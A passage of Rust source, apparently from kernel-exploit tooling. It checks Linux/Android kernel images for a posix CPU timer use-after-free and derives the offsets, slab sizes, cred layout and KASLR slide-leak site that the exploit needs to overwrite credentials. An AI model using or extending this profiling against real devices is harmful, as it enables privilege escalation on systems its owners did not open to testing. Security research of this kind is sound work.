                let imm = caps.get(2).and_then(|m| hex(m.as_str())).unwrap_or(0);
                if let Some(page) = pages.get(&reg) {
                    return Some(page.wrapping_add(imm));
                }
            }
        }
    }
    None
}

/// The `kmem:kmem_cache_alloc` call site of `do_timer_create`'s
/// `posix_timers_cache` allocation (the return address after the `bl`, which
/// `_RET_IP_` reports). An image offset from `_text`, derived from the image
/// alone — independent of the timer verdict and of KDP suppression.
fn create_site(kernel: &[u8], syms: &Symbols) -> Option<(u64, String)> {
    let timer_cache = syms
        .rel("posix_timers_cache")
        .or_else(|| posix_cache_from_init(kernel, syms));
    timer_cache.and_then(|cache| {
        low21_site_rel(
            kernel,
            syms,
            "do_timer_create",
            cache,
            &["kmem_cache_alloc_noprof", "kmem_cache_alloc"],
        )
    })
}

/// The `kmem_timer_create` slide-leak site for a KDP profile
/// (`ghostlock.umh.slide_leak`): `do_timer_create` -> `posix_timers_cache`
/// allocation. Derived even when the timer analysis is suppressed.
pub fn derive_create_site(kernel: &[u8], ks: &Kallsyms) -> Option<u64> {
    let syms = Symbols::new(ks).ok()?;
    create_site(kernel, &syms).map(|(site, _)| site)
}

/// The two trace sites, without the BTF layout.
fn derive_sites(
    kernel: &[u8],
    syms: &Symbols,
    notes: &mut Vec<String>,
) -> (Option<TraceSites>, BTreeMap<String, Source>) {
    let mut sources = BTreeMap::new();
    let timer = create_site(kernel, syms);
    let mut task = low21_site(
        kernel,
        syms,
        "copy_process",
        "task_struct_cachep",
        &[
            "kmem_cache_alloc_node_noprof",
            "kmem_cache_alloc_node",
            "kmem_cache_alloc_noprof",
            "kmem_cache_alloc",
        ],
    );
    if task.is_none() {
        // 6.1 keeps dup_task_struct() out of line: the allocation, and the
        // return address the kmem trace records, live there.
        task = low21_site(
            kernel,
            syms,
            "dup_task_struct",
            "task_struct_cachep",
            &[
                "kmem_cache_alloc_node_noprof",
                "kmem_cache_alloc_node",
                "kmem_cache_alloc_noprof",
                "kmem_cache_alloc",
            ],
        );
    }
    if timer.is_none() {
        notes.push("do_timer_create: no kmem_cache_alloc(posix_timers_cache) call".to_string());
    }
    if task.is_none() {
        notes.push("copy_process/dup_task_struct: no task_struct_cachep allocation".to_string());
    }
    match (timer, task) {
        (Some((timer_site, _)), Some((copy_process_site, _))) => {
            sources.insert("timer_site_lower_21bit".to_string(), Source::Image);
            sources.insert("task_alloc_site_lower_21bit".to_string(), Source::Image);
            sources.insert("static_timer_site".to_string(), Source::Image);
            (Some(TraceSites { timer_site, copy_process_site }), sources)
        }
        _ => (None, sources),
    }
}

/// BTF layout: struct sizes, the task/cred offsets, the cred overlay.
#[allow(clippy::type_complexity)]
fn derive_btf_layout(
    btf: &Btf,
) -> (
    Option<Layout>,
    Option<CredLayout>,
    Option<(u32, u32)>,
    BTreeMap<String, Source>,
) {
    let mut sources = BTreeMap::new();
    let trace_gfp_off = btf.field("trace_event_raw_mm_page_alloc", "gfp_flags");
    let trace_gfp_size = btf.direct_field_size("trace_event_raw_mm_page_alloc", "gfp_flags");
    let trace = match (trace_gfp_off, trace_gfp_size) {
        (Some(off), Some(size)) => {
            sources.insert("trace.gfp_offset".to_string(), Source::Btf);
            sources.insert("trace.gfp_size".to_string(), Source::Btf);
            Some((off, size))
        }
        _ => None,
    };
    let Some(sizeof_task) = btf.size("task_struct") else {
        return (None, None, trace, sources);
    };
    let Some(sizeof_cred) = btf.size("cred") else {
        return (None, None, trace, sources);
    };
    let Some(sizeof_kitimer) = btf.size("k_itimer") else {
        return (None, None, trace, sources);
    };
    let Some(task_cred) = btf.field("task_struct", "cred") else {
        return (None, None, trace, sources);
    };
    let Some(cred_uid) = btf.field("cred", "uid") else {
        return (None, None, trace, sources);
    };
    let layout = Layout {
        task_cred,
        cred_uid,
        sizeof_task,
        sizeof_cred,
        sizeof_kitimer,
    };
    for field in [
        "task_alloc_size",
        "cred_request_size",
        "cred_alloc_size",
        "timer_object_size",
        "task_cred_offset",
        "cred_uid_offset",
    ] {
        sources.insert(field.to_string(), Source::Btf);
    }

    let (Some(caps_offset), Some(security_offset), Some(user_offset), Some(group_info_offset)) = (
        btf.field("cred", "cap_inheritable"),
        btf.field("cred", "security"),
        btf.field("cred", "user"),
        btf.field("cred", "group_info"),
    ) else {
        return (Some(layout), None, trace, sources);
    };
    let usage_size = btf
        .direct_field_size("cred", "usage")
        .unwrap_or(4);
    let caps_count = if btf.field("cred", "cap_ambient").is_some() { 5 } else { 4 };
    let cred = Some(CredLayout {
        usage_size,
        caps_offset,
        caps_count,
        security_offset,
        user_offset,
        user_ns_offset: btf.field("cred", "user_ns"),
        ucounts_offset: btf.field("cred", "ucounts"),
        group_info_offset,
        /* 6.18 split the cred LSM blob into `cred_security_struct` (osid/sid/
         * ...); older kernels store it in `task_security_struct`. */
        sid_offset: btf
            .field("cred_security_struct", "sid")
            .or_else(|| btf.field("task_security_struct", "sid")),
        security_blob: None,
    });
    for field in [
        "cred_usage_size",
        "cred_caps_offset",
        "cred_security_offset",
        "cred_user_offset",
        "cred_group_info_offset",
    ] {
        sources.insert(field.to_string(), Source::Btf);
    }
    (Some(layout), cred, trace, sources)
}

fn layout_from_template(template: &Template) -> (Layout, CredLayout, Sizes) {
    (
        Layout {
            task_cred: template.off_task_cred as u32,
            cred_uid: template.cred_uid_off,
            sizeof_task: template.task_alloc_bytes as u32,
            sizeof_cred: template.cred_req as u32,
            sizeof_kitimer: template.timer_alloc as u32,
        },
        template.cred,
        Sizes {
            timer_alloc: template.timer_alloc,
            cred_req: template.cred_req,
            cred_alloc: template.cred_alloc,
            task_bytes: template.task_alloc_bytes,
        },
    )
}

/// Apply `--layout key=value` overrides; unknown keys are an error.
fn apply_overrides(
    layout: &mut Option<Layout>,
    sizes: &mut Option<Sizes>,
    cred: &mut Option<CredLayout>,
    overrides: &BTreeMap<String, u64>,
    sources: &mut BTreeMap<String, Source>,
) -> Result<()> {
    for (key, value) in overrides {
        match key.as_str() {
            "task_cred_offset" => {
                layout.get_or_insert(Layout::zero()).task_cred = *value as u32;
                sources.insert(key.clone(), Source::Explicit);
            }
            "cred_uid_offset" => {
                layout.get_or_insert(Layout::zero()).cred_uid = *value as u32;
                sources.insert(key.clone(), Source::Explicit);
            }
            "timer_object_size" => {
                sizes.get_or_insert(Sizes::zero()).timer_alloc = *value;
                sources.insert(key.clone(), Source::Explicit);
            }
            "cred_request_size" => {
                sizes.get_or_insert(Sizes::zero()).cred_req = *value;
                sources.insert(key.clone(), Source::Explicit);
            }
            "cred_alloc_size" => {
                sizes.get_or_insert(Sizes::zero()).cred_alloc = *value;
                sources.insert(key.clone(), Source::Explicit);
            }
            "task_alloc_size" => {
                sizes.get_or_insert(Sizes::zero()).task_bytes = *value;
                sources.insert(key.clone(), Source::Explicit);
            }
            "cred_usage_size" | "cred_caps_offset" | "cred_security_offset" | "cred_user_offset"
            | "cred_user_ns_offset" | "cred_ucounts_offset" | "cred_group_info_offset"
            | "security_sid_offset" => {
                let cred = cred.get_or_insert(CredLayout::zero());
                let slot = match key.as_str() {
                    "cred_usage_size" => &mut cred.usage_size,
                    "cred_caps_offset" => &mut cred.caps_offset,
                    "cred_security_offset" => &mut cred.security_offset,
                    "cred_user_offset" => &mut cred.user_offset,
                    "cred_group_info_offset" => &mut cred.group_info_offset,
                    "cred_user_ns_offset" => {
                        cred.user_ns_offset = Some(*value as u32);
                        sources.insert(key.clone(), Source::Explicit);
                        continue;
                    }
                    "cred_ucounts_offset" => {
                        cred.ucounts_offset = Some(*value as u32);
                        sources.insert(key.clone(), Source::Explicit);
                        continue;
                    }
                    "security_sid_offset" => {
                        cred.sid_offset = Some(*value as u32);
                        sources.insert(key.clone(), Source::Explicit);
                        continue;
                    }
                    _ => unreachable!(),
                };
                *slot = *value as u32;
                sources.insert(key.clone(), Source::Explicit);
            }
            "timer_node_offset" => {
                sources.insert(key.clone(), Source::Explicit);
            }
            "trace.gfp_offset" | "trace.gfp_size" => {
                sources.insert(key.clone(), Source::Explicit);
            }
            other => {
                return Err(ExtractError::new(format!("unknown --layout key {other}")));
            }
        }
    }
    Ok(())
}

impl Layout {
    fn zero() -> Layout {
        Layout {
            task_cred: 0,
            cred_uid: 0,
            sizeof_task: 0,
            sizeof_cred: 0,
            sizeof_kitimer: 0,
        }
    }
}

impl Sizes {
    fn zero() -> Sizes {
        Sizes {
            timer_alloc: 0,
            cred_req: 0,
            cred_alloc: 0,
            task_bytes: 0,
        }
    }
}

impl CredLayout {
    fn zero() -> CredLayout {
        CredLayout {
            usage_size: 0,
            caps_offset: 0,
            caps_count: 0,
            security_offset: 0,
            user_offset: 0,
            user_ns_offset: None,
            ucounts_offset: None,
            group_info_offset: 0,
            sid_offset: None,
            security_blob: None,
        }
    }
}

/// The SELinux cred-blob offset inside the composite LSM `cred->security`
/// blob (`selinux_blob_sizes.lbs_cred`), computed the way the kernel assigns
/// it in `lsm_set_blob_size()`: walk the LSM order (CONFIG_LSM, overridden by
/// the `lsm=`/`security=`/`selinux=` command-line tokens), accumulate each
/// enabled cred-blob LSM's BTF size aligned to a pointer. Only landlock,
/// selinux, smack and apparmor carry a cred blob in 6.x.
fn derive_cred_security_blob(
    btf: &crate::btf::Btf,
    config: &BTreeMap<String, String>,
    options: &Options,
) -> std::result::Result<u32, String> {
    if options.cmdline_selinux_off {
        return Err("selinux=0 on the command line".to_string());
    }
    if let Some(major) = options.cmdline_security.as_deref() {
        if major != "selinux" {
            return Err(format!(
                "security={major} on the command line selects another legacy major LSM"
            ));
        }
    }
    let cfg = |key: &str| config.get(key).map(String::as_str).unwrap_or("n");
    let order = options
        .cmdline_lsm
        .clone()
        .or_else(|| config.get("CONFIG_LSM").cloned())
        .filter(|text| !text.trim().is_empty())
        .ok_or_else(|| "no CONFIG_LSM in the image config".to_string())?;
    let mut cur: u32 = 0;
    let mut selinux: Option<u32> = None;
    let mut seen: Vec<String> = Vec::new();
    for name in order.split(',').map(str::trim).filter(|s| !s.is_empty()) {
        let (compiled, size) = match name {
            "landlock" => (
                cfg("CONFIG_SECURITY_LANDLOCK") == "y",
                btf.size("landlock_cred_security"),
            ),
            "selinux" => (
                cfg("CONFIG_SECURITY_SELINUX") == "y",
                btf.size("cred_security_struct")
                    .or_else(|| btf.size("task_security_struct")),
            ),
            "smack" => (
                cfg("CONFIG_SECURITY_SMACK") == "y",
                btf.size("task_smack"),
            ),
            "apparmor" => (cfg("CONFIG_SECURITY_APPARMOR") == "y", Some(8)),
            _ => continue,
        };
        if !compiled {
            continue;
        }
        let size = size.ok_or_else(|| {
            format!("BTF has no size for the {name} cred-blob struct")
        })?;
        let off = (cur + 7) & !7;
        if name == "selinux" {
            selinux = Some(off);
        }
        seen.push(format!("{name}@{off}+{size}"));
        cur = off + size;
    }
    if let Some(off) = selinux {
        return Ok(off);
    }
    Err(format!(
        "SELinux is not an enabled LSM in the order '{order}' (cred-blob LSMs: {})",
        if seen.is_empty() { "none".to_string() } else { seen.join(",") }
    ))
}

/// Full analysis over an already-parsed image.
///
/// The merged extractor parses each image once: the caller supplies the kernel
/// slice, release string, recovered kallsyms and (optional) BTF from its own
/// pass. [`derive`] wraps this with a whole-image load for the lab registry.
pub fn analyze(
    kernel: &[u8],
    release: Option<String>,
    ks: &Kallsyms,
    btf: Option<&Btf>,
    options: &Options,
) -> Result<Analysis> {
    let syms = Symbols::new(ks)?;
    let config = ikconfig::embedded_config(kernel);

    let mut analysis = Analysis {
        release,
        text_base: Some(syms.text_base()),
        symbol_count: ks.symbols.len(),
        has_btf: btf.is_some(),
        has_ikconfig: config.is_some(),
        config: config.clone().unwrap_or_default(),
        sites: None,
        data_symbols: BTreeMap::new(),
        layout: None,
        cred: None,
        sizes: None,
        task_struct_dynamic: false,
        task_struct_base: None,
        timer_node_off: None,
        trace_gfp_off: None,
        trace_gfp_size: None,
        sources: BTreeMap::new(),
        corroborated: BTreeMap::new(),
        suspect: BTreeMap::new(),
        order: None,
        del: None,
        trigger: None,
        verdict: Verdict::Unknown("not checked".to_string()),
        runtime: options.runtime.clone(),
        missing: Vec::new(),
        warnings: Vec::new(),
        notes: Vec::new(),
    };

    // --- vulnerability state (always; BTF-free) ----------------------------
    match syms.rel("begin_new_exec") {
        Some(begin_new_exec) => {
            let code =
                disassemble_function(kernel, begin_new_exec, syms.extent(begin_new_exec))?;
            analysis.order = Some(check_exec_timer_order(&code, &syms));
        }
        None => analysis
            .notes
            .push("begin_new_exec: symbol absent".to_string()),
    }
    let del = match syms.rel("posix_cpu_timer_del") {
        Some(del_start) => {
            let code = disassemble_function(kernel, del_start, syms.extent(del_start))?;
            check_posix_cpu_timer_del(
                &code,
                syms.rel("pid_task"),
                &[syms.rel("timerqueue_del"), syms.rel("rb_erase")],
                syms.rel("__rcu_read_unlock"),
            )
        }
        None => None,
    };
    analysis.del = del;
    if analysis.del.is_none() {
        analysis
            .notes
            .push("posix_cpu_timer_del: pid_task() call or NULL branch not recognised".to_string());
    }
    // The bug needs both halves: the exec path leaves a stale node when the
    // pid vanishes, and the delete path does not dequeue it. Either half fixed
    // rules the exploit out; a check that could not run is `unknown`.
    analysis.verdict = match (&analysis.order, &analysis.del) {
        (Some(order), _) if order.known && order.cleanup_first => Verdict::Patched,
        (_, Some(del)) if !del.leaves_node_queued => Verdict::Patched,
        (Some(order), Some(_)) if order.known => Verdict::Vulnerable,
        (None, _) => Verdict::Unknown("begin_new_exec not recognised".to_string()),
        (_, None) => Verdict::Unknown("posix_cpu_timer_del not recognised".to_string()),
        (Some(_), Some(_)) => {
            Verdict::Unknown("begin_new_exec: no fallible operation call found".to_string())
        }
    };

    if options.detect_only {
        return Ok(analysis);
    }

    // --- exec trigger shape ------------------------------------------------
    analysis.trigger = Some(check_trigger_shape(kernel, &syms));

    // --- sites -------------------------------------------------------------
    let (sites, site_sources) = derive_sites(kernel, &syms, &mut analysis.notes);
    analysis.sites = sites;
    analysis.sources.extend(site_sources);

    // --- data symbols ------------------------------------------------------
    for (macro_name, symbol) in DATA_SYMBOLS {
        let value = syms.rel(symbol).map(|rel| syms.abs(rel));
        if value.is_some() {
            analysis
                .sources
                .insert((*macro_name).to_string(), Source::Image);
        }
        analysis.data_symbols.insert((*macro_name).to_string(), value);
    }

    // --- layout ------------------------------------------------------------
    if !options.no_layout {
        let mut sources = BTreeMap::new();
        let mut layout = None;
        let mut cred = None;
        match (btf, options.layout_template.as_deref()) {
            (Some(btf), _) => {
                let (btf_layout, btf_cred, btf_trace, btf_sources) =
                    derive_btf_layout(btf);
                layout = btf_layout;
                cred = btf_cred;
                if let Some((off, size)) = btf_trace {
                    analysis.trace_gfp_off = Some(off);
                    analysis.trace_gfp_size = Some(size);
                }
                sources.extend(btf_sources);
            }
            (None, Some(name)) => {
                let template = facts::template_by_name(name).ok_or_else(|| {
                    ExtractError::new(format!(
                        "unknown --layout-template {name} (known: 5.10)"
                    ))
                })?;
                let (t_layout, t_cred, _) = layout_from_template(template);
                layout = Some(t_layout);
                cred = Some(t_cred);
                analysis.timer_node_off = Some(template.timer_node_off);
                analysis.trace_gfp_off = Some(template.trace_gfp_off);
                analysis.trace_gfp_size = Some(template.trace_gfp_size);
                sources.insert("timer_node_offset".to_string(), Source::Template);
                sources.insert("trace.gfp_offset".to_string(), Source::Template);
                sources.insert("trace.gfp_size".to_string(), Source::Template);
                for field in [
                    "task_alloc_size",
                    "cred_request_size",
                    "cred_alloc_size",
                    "timer_object_size",
                    "task_cred_offset",
                    "cred_uid_offset",
                    "cred_usage_size",
                    "cred_caps_offset",
                    "cred_security_offset",
                    "cred_user_offset",
                    "cred_group_info_offset",
                ] {
                    sources.insert(field.to_string(), Source::Template);
                }
                analysis.warnings.push(format!(
                    "layout template 5.10 applied (no BTF): every template field is labelled and needs runtime corroboration"
                ));
            }
            (None, None) => {
                analysis.warnings.push(
                    "no BTF and no --layout-template: sizes and offsets are not derivable".to_string(),
                );
            }
        }
        /* SELinux's cred blob offset inside cred->security: the composite
         * LSM blob is laid out at boot by lsm_set_blob_size() in lsm_order
         * (CONFIG_LSM, or `lsm=`): offset = ALIGN(prev, 8); size = the blob
         * struct's BTF size.  When another cred-blob LSM (Landlock) is
         * enabled ahead of SELinux its blob owns offset 0 and SELinux's
         * starts later (16 on CPH2695 6.18.21). */
        if let (Some(btf), Some(cred)) = (btf, cred.as_mut()) {
            match derive_cred_security_blob(btf, &analysis.config, options) {
                Ok(off) => {
                    /* 0 is the schema default (SELinux is the first cred-blob
                     * LSM): keep it unstated so every pre-Landlock profile is
                     * byte-identical. */
                    if off > 0 {
                        cred.security_blob = Some(off);
                        analysis
                            .sources
                            .insert("cred_security_blob".to_string(), Source::Btf);
                        analysis.notes.push(format!(
                            "timer: kernel.struct.cred.security_blob: CONFIG_LSM puts an \
                             earlier cred-blob LSM ahead of SELinux; the SELinux cred blob \
                             starts at offset {off} of cred->security"
                        ));
                    }
                }
                Err(reason) => {
                    let risky = ["CONFIG_SECURITY_LANDLOCK", "CONFIG_SECURITY_SMACK",
                                 "CONFIG_SECURITY_APPARMOR"]
                        .iter()
                        .any(|key| {
                            analysis.config.get(*key).map(String::as_str) == Some("y")
                        });
                    if risky {
                        analysis.warnings.push(format!(
                            "timer: kernel.struct.cred.security_blob not derived: {reason}"
                        ));
                    }
                }
            }
        }
        let mut sizes = if let Some(layout) = &layout {
            Some(Sizes {
                timer_alloc: plain_cache_size(layout.sizeof_kitimer as u64),
                cred_req: layout.sizeof_cred as u64,
                cred_alloc: hwcache_size(layout.sizeof_cred as u64),
                task_bytes: layout.sizeof_task as u64,
            })
        } else {
            None
        };
        apply_overrides(&mut layout, &mut sizes, &mut cred, &options.overrides, &mut sources)?;

        /* Image first: the cache request sizes are the allocator's own
         * compile-time constants (`kmem_cache_create*(name, size, …)`), and
         * they are what the trace reports as `bytes_req`. BTF `sizeof(T)` is a
         * layout fact, not the same domain: a vendor build can create the
         * cache with a different size (iQOO 12 `cred_jar`: image 184, BTF 176,
         * and `prepare_creds` copies 176). So a disagreement here is a
         * warning and the image value is used — never `suspect`, and never a
         * reason to drop the timer block. When the image cannot answer, the
         * BTF value is a labelled fallback (`btf-fallback`). The cred stride
         * is image + create flags, not a BTF fact. */
        /* The init-function shapes are handled for the 5.x and 6.x stores
         * (CFI thunk vs body, `add x0` vs `add xN; mov x0, xN`). */
        let image = crate::cache_sizes::derive(kernel, &syms.rel_map(), syms.sorted());
        let config_dynamic = analysis
            .config
            .get("CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE")
            .map(String::as_str)
            == Some("y");
        /* The task_struct cache size comes from the boot command line when
         * the config says the cache takes arch_task_struct_size at run time,
         * or when fork_init loads the variable (the disassembly fact). An
         * immediate found by the derivation wins over a config that disagrees. */
        let dynamic =
            image.task_struct_dynamic || (config_dynamic && image.task_struct.is_none());
        analysis.task_struct_dynamic = dynamic;
        if config_dynamic && image.task_struct.is_some() {
            analysis.warnings.push(format!(
                "timer: task_alloc_size: CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE=y but \
                 fork_init passes the immediate {}; using the image immediate",
                image.task_struct.unwrap_or(0)
            ));
        }
        if image.task_struct_dynamic && analysis.has_ikconfig && !config_dynamic {
            analysis.warnings.push(
                "timer: task_alloc_size: fork_init loads arch_task_struct_size but \
                 CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE is not y"
                    .to_string(),
            );
        }
        let mut sizes_now = sizes.take().unwrap_or_else(Sizes::zero);
        if dynamic {
            if let Some(bootarg) = options.task_struct_bootarg.as_ref() {
                if sizes_now.task_bytes != 0 {
                    let base = sizes_now.task_bytes;
                    let value = base.wrapping_add(bootarg.delta);
                    analysis.task_struct_base = Some(base);
                    sizes_now.task_bytes = value;
                    sources.insert("task_alloc_size".to_string(), Source::Bootarg);
                    analysis.notes.push(format!(
                        "timer: task_alloc_size: dynamic task_struct: sizeof {base} + \
                         android_arch_task_struct_size={} -> {value} ({})",
                        bootarg.delta,
                        bootarg.token.as_deref().unwrap_or("default, no token"),
                    ));
                    if let Some(source) = &bootarg.source {
                        analysis.notes.push(format!(
                            "timer: task_alloc_size: android_arch_task_struct_size \
                             carried by {source}"
                        ));
                    }
                }
            } else if image.task_struct_dynamic {
                analysis.warnings.push(
                    "timer: task_alloc_size: the image loads arch_task_struct_size from a \
                     runtime variable; BTF (or the labelled template) is the fallback"
                        .to_string(),
                );
            }
        }
        for (field, label, image_value, slot) in [
            ("timer_object_size", "k_itimer", image.posix_timers, &mut sizes_now.timer_alloc),
            ("task_alloc_size", "task_struct", image.task_struct, &mut sizes_now.task_bytes),
            ("cred_request_size", "cred", image.cred, &mut sizes_now.cred_req),
        ] {
            if field == "task_alloc_size" && dynamic && options.task_struct_bootarg.is_some() {
                /* Already resolved from the boot command line above. */
                continue;
            }
            let Some(value) = image_value else {
                if sources.get(field) == Some(&Source::Btf) {
                    analysis.warnings.push(format!(
                        "timer: {field}: the image has no create-site immediate; BTF \
                         sizeof(struct {label}) = {} is the labelled fallback (heuristic: \
                         it assumes the cache was created with sizeof)",
                        *slot
                    ));
                    sources.insert(field.to_string(), Source::BtfFallback);
                }
                continue;
            };
            let fallback = sources.get(field).copied();
            if *slot == value {
                if fallback == Some(Source::Btf) {
                    analysis.corroborated.insert(field.to_string(), Source::Image);
                } else {
                    sources.insert(field.to_string(), Source::Image);
                }
                continue;
            }
            match fallback {
                Some(Source::Btf) => analysis.warnings.push(format!(
                    "timer: {field}: BTF sizeof(struct {label}) = {} is a layout fact; the \
                     image creates the cache with {value}, which is the allocator request the \
                     trace reports; the image value is used",
                    *slot
                )),
                Some(Source::Template) => analysis.warnings.push(format!(
                    "timer: {field}: the 5.10 template {} is superseded by the image's \
                     allocator constant {value}",
                    *slot
                )),
                Some(Source::Explicit) => analysis.warnings.push(format!(
                    "timer: {field}: the operator override {} is superseded by the image's \
                     allocator constant {value}",
                    *slot
                )),
                _ => {}
            }
            *slot = value;
            sources.insert(field.to_string(), Source::Image);
        }
        if let Some(value) = image.cred_alloc {
            if sizes_now.cred_alloc != 0 && sizes_now.cred_alloc != value {
                analysis.warnings.push(format!(
                    "timer: cred_alloc_size: {} superseded by the image's create \
                     flags ({value})",
                    sizes_now.cred_alloc
                ));
            }
            sizes_now.cred_alloc = value;
            sources.insert("cred_alloc_size".to_string(), Source::Image);
        }
        if dynamic
            && analysis.task_struct_base.is_none()
            && sizes_now.task_bytes != 0
        {
            analysis.task_struct_base = Some(sizes_now.task_bytes);
        }
        /* An image-only sizes object is useful; an all-zero one is not (the
         * block stays underived, as before). */
        sizes = (sizes_now.timer_alloc != 0
            || sizes_now.task_bytes != 0
            || sizes_now.cred_req != 0
            || sizes_now.cred_alloc != 0)
        .then_some(sizes_now);

        // timer_node_off: the k_itimer `it` member starts with cpu_timer.node.
        // BTF is the primary; `common_timer_create`'s `add x0, x0, #imm` before
        // `bl hrtimer_init` is the same-domain witness (or the primary when
        // the image has no BTF).
        if let Some(btf) = btf {
            if let Some(it) = btf.field("k_itimer", "it") {
                analysis.timer_node_off = Some(it as u64);
                sources.insert("timer_node_offset".to_string(), Source::Btf);
            }
        }
        if let Some(image_node) =
            crate::cache_sizes::node_offset(kernel, &syms.rel_map(), syms.sorted())
        {
            match (analysis.timer_node_off, btf.is_some()) {
                (Some(current), true) if current != image_node => {
                    analysis.warnings.push(format!(
                        "timer: node_offset: BTF says {current:#x}; common_timer_create \
                         passes +{image_node:#x}; suspect, not emitted"
                    ));
                    analysis.suspect.insert(
                        "timer_node_offset".to_string(),
                        format!("btf {current:#x} vs image {image_node:#x}"),
                    );
                    analysis.timer_node_off = None;
                }
                (Some(current), _) if current != image_node => {
                    analysis.warnings.push(format!(
                        "timer: node_offset: the 5.10 template {current:#x} is superseded \
                         by common_timer_create's +{image_node:#x}"
                    ));
                    analysis.timer_node_off = Some(image_node);
                    sources.insert("timer_node_offset".to_string(), Source::Image);
                }
                (None, _) => {
                    analysis.timer_node_off = Some(image_node);
                    sources.insert("timer_node_offset".to_string(), Source::Image);
                }
                _ => {
                    /* Equal values: BTF stays the primary and the image
                     * argument is its same-domain witness; a template value
                     * is superseded with the image as the source. */
                    if sources.get("timer_node_offset") == Some(&Source::Btf) {
                        analysis.corroborated.insert(
                            "timer_node_offset".to_string(),
                            Source::Image,
                        );
                    } else {
                        sources.insert("timer_node_offset".to_string(), Source::Image);
                    }
                }
            }
        }
        if let (Some(node), Some(source)) = (
            analysis.timer_node_off,
            options.overrides.get("timer_node_offset"),
        ) {
            if node != *source {
                analysis.warnings.push(format!(
                    "timer_node_offset override {source:#x} differs from the image's {node:#x}"
                ));
                analysis.timer_node_off = Some(*source);
            }
        }
        if let Some(node) = analysis.timer_node_off {
            if node != 0x78 {
                analysis.warnings.push(format!(
                    "k_itimer node offset {node:#x} differs from the tool's compiled 0x78"
                ));
            }
        }

        analysis.layout = layout;
        analysis.cred = cred;
        analysis.sizes = sizes;
        analysis.sources.extend(sources);
    }

    // --- runtime facts: complete and verify --------------------------------
    if let Some(runtime) = &options.runtime {
        verify_runtime(&mut analysis, runtime)?;
    }

    // --- config ------------------------------------------------------------
    if analysis.has_ikconfig {
        for (symbol, wanted) in ikconfig::REQUIRED_CONFIG {
            match analysis.config.get(*symbol) {
                Some(value) if value == wanted => {}
                Some(value) => analysis.warnings.push(format!(
                    "{symbol} = {value} (the exploit needs {wanted})"
                )),
                None => analysis
                    .warnings
                    .push(format!("{symbol} absent from the image config")),
            }
        }
    } else {
        analysis
            .warnings
            .push("image carries no IKCONFIG blob; config checks are runtime-only".to_string());
    }

    // --- required fields ---------------------------------------------------
    analysis.missing = analysis.check_real_path();
    Ok(analysis)
}

/// How a runtime `task_struct` slab line reconciles with the dynamic size.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TaskSlabOutcome {
    Corroborated,
    Overridden(u64),
}

/// Validate a runtime `/proc/slabinfo` `task_struct` objsize (`s->size`, the
/// allocation side) against a dynamic `arch_task_struct_size`.
///
/// `base` is `sizeof(struct task_struct)`; `derived` is the current
/// `task_alloc_size` (the bootarg-derived size when `from_bootarg` is true,
/// else the sizeof fallback). SLUB rounds the request up to the 64-byte cache
/// line.
fn reconcile_dynamic_task_slab(
    base: u64,
    derived: u64,
    from_bootarg: bool,
    slab: u64,
    vendor_max: u64,
) -> Result<TaskSlabOutcome> {
    let upper = align_up(base.saturating_add(vendor_max), CACHE_LINE);
    if slab < base || slab > upper {
        return Err(ExtractError::new(format!(
            "task_struct slab size {slab} is outside the dynamic range [{base}, {upper}] \
             (sizeof + CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX={vendor_max})"
        )));
    }
    if from_bootarg {
        let aligned = align_up(derived, CACHE_LINE);
        if slab != derived && slab != aligned {
            return Err(ExtractError::new(format!(
                "task_struct slab size {slab} disagrees with the boot command line's \
                 dynamic size {derived} (sizeof {base} + android_arch_task_struct_size)"
            )));
        }
        return Ok(TaskSlabOutcome::Corroborated);
    }
    if derived == 0 || slab != derived {
        Ok(TaskSlabOutcome::Overridden(slab))
    } else {
        Ok(TaskSlabOutcome::Corroborated)
    }
}

/// Fold the runtime fact file into the analysis, refusing disagreements.
fn verify_runtime(analysis: &mut Analysis, runtime: &RuntimeFacts) -> Result<()> {
    if let (Some(expected), Some(measured)) = (analysis.release.as_deref(), runtime.uname.as_deref())
    {
        if expected != measured {
            return Err(ExtractError::new(format!(
                "runtime facts are for {measured}, the image is {expected}"
            )));
        }
    }

    // Sizes: BTF/template vs the slab lines. The slab's `objsize` is the
    // allocation side, so timer_object_size and cred_alloc_size must match exactly; the
    // requested sizes must not exceed it.
    if let Some(sizes) = &mut analysis.sizes {
        if let Some(slab) = runtime.slab_size("posix_timers_cache") {
            if sizes.timer_alloc != 0 && sizes.timer_alloc != slab {
                return Err(ExtractError::new(format!(
                    "posix_timers_cache objsize {slab} disagrees with the derived timer_object_size {}",
                    sizes.timer_alloc
                )));
            }
            if sizes.timer_alloc == 0 {
                sizes.timer_alloc = slab;
                analysis
                    .sources
                    .insert("timer_object_size".to_string(), Source::Slabinfo);
            }
            analysis
                .corroborated
                .insert("timer_object_size".to_string(), Source::Slabinfo);
        }
        if let Some(slab) = runtime.slab_size("cred_jar") {
            if sizes.cred_alloc != 0 && sizes.cred_alloc != slab {
                return Err(ExtractError::new(format!(
                    "cred_jar objsize {slab} disagrees with the derived cred_alloc {}",
                    sizes.cred_alloc
                )));
            }
            if sizes.cred_alloc == 0 {
                sizes.cred_alloc = slab;
                analysis
                    .sources
                    .insert("cred_alloc_size".to_string(), Source::Slabinfo);
            }
            analysis
                .corroborated
                .insert("cred_alloc_size".to_string(), Source::Slabinfo);
        }
        if let Some(slab) = runtime.slab_size("task_struct") {
            if analysis.task_struct_dynamic {
                /* The cache size is sizeof + the boot command line's
                 * android_arch_task_struct_size delta. `/proc/slabinfo`'s
                 * objsize is SLUB's s->size (the trace's bytes_alloc), so it
                 * may round the request up to the 64-byte cache line. */
                let base = analysis.task_struct_base.ok_or_else(|| {
                    ExtractError::new(
                        "task_struct is dynamic but the sizeof base was not derived; \
                         cannot validate the runtime slab size",
                    )
                })?;
                let max = analysis
                    .config
                    .get("CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX")
                    .and_then(|value| value.parse::<u64>().ok())
                    .ok_or_else(|| {
                        ExtractError::new(
                            "task_struct is dynamic but CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX \
                             is absent from the image config; cannot validate the runtime slab",
                        )
                    })?;
                let from_bootarg =
                    analysis.sources.get("task_alloc_size") == Some(&Source::Bootarg);
                match reconcile_dynamic_task_slab(
                    base,
                    sizes.task_bytes,
                    from_bootarg,
                    slab,
                    max,
                )? {
                    TaskSlabOutcome::Corroborated => {
                        analysis
                            .corroborated
